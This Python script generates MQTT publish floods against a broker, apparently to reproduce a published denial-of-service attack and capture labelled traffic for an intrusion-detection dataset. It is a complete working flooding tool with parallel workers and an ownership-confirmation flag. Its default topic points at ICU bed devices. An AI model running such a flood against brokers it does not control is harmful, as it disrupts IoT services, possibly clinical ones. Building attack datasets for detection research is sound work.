"""MQTT publish-flood load generator for the lab's own broker.

This reproduces the "MQTT publish flood" attack from Hussain et al. (Sensors
2021) for building an IDS dataset. It opens one or more MQTT connections to the
LAB broker and publishes messages as fast as it can for a bounded time, so you
can capture a window of attack traffic and label it.

Only ever point this at your own isolated lab broker. It refuses to run unless
you pass --i-own-this-broker, as a guard against aiming it somewhere by mistake.
"""
import argparse, time, threading, itertools
import paho.mqtt.client as mqtt
from paho.mqtt.enums import CallbackAPIVersion

def worker(idx, args, stop_at, counter):
    c = mqtt.Client(CallbackAPIVersion.VERSION2, client_id=f"{args.client_prefix}{idx}")
    c.connect(args.broker, args.port, keepalive=60)
    c.loop_start()
    payload = b"x" * args.size
    n = 0
    while time.time() < stop_at:
        c.publish(args.topic, payload, qos=args.qos)
        n += 1
        if args.rate:                      # optional throttle: messages/sec per worker
            time.sleep(1.0 / args.rate)
    c.loop_stop(); c.disconnect()
    counter[idx] = n

def main():
    p = argparse.ArgumentParser(description="MQTT publish-flood generator for your own lab broker")
    p.add_argument("--broker", default="broker", help="lab broker hostname/IP")
    p.add_argument("--port", type=int, default=1883)
    p.add_argument("--topic", default="icu/bed1/flood")
    p.add_argument("--duration", type=float, default=30, help="seconds to run")
    p.add_argument("--workers", type=int, default=5, help="parallel connections")
    p.add_argument("--qos", type=int, default=0, choices=[0,1,2])
    p.add_argument("--size", type=int, default=64, help="payload bytes")
    p.add_argument("--rate", type=float, default=0, help="msgs/sec per worker (0 = as fast as possible)")
    p.add_argument("--client-prefix", default="flooder-")
    p.add_argument("--i-own-this-broker", action="store_true",
                   help="required: confirms this is your own isolated lab broker")
    args = p.parse_args()
    if not args.i_own_this_broker:
        p.error("refusing to run without --i-own-this-broker (point this only at your own lab broker)")

    stop_at = time.time() + args.duration
    counter = {}
    threads = [threading.Thread(target=worker, args=(i, args, stop_at, counter)) for i in range(args.workers)]
    print(f"flood: {args.workers} workers -> {args.broker}:{args.port} topic '{args.topic}' "
          f"for {args.duration}s (qos {args.qos}, {args.size}B)", flush=True)
    t0 = time.time()
    for t in threads: t.start()
    for t in threads: t.join()
    total = sum(counter.values()); elapsed = time.time() - t0
    print(f"flood: done. {total} messages in {elapsed:.1f}s = {total/elapsed:,.0f} msg/s", flush=True)

if __name__ == "__main__":
    main()
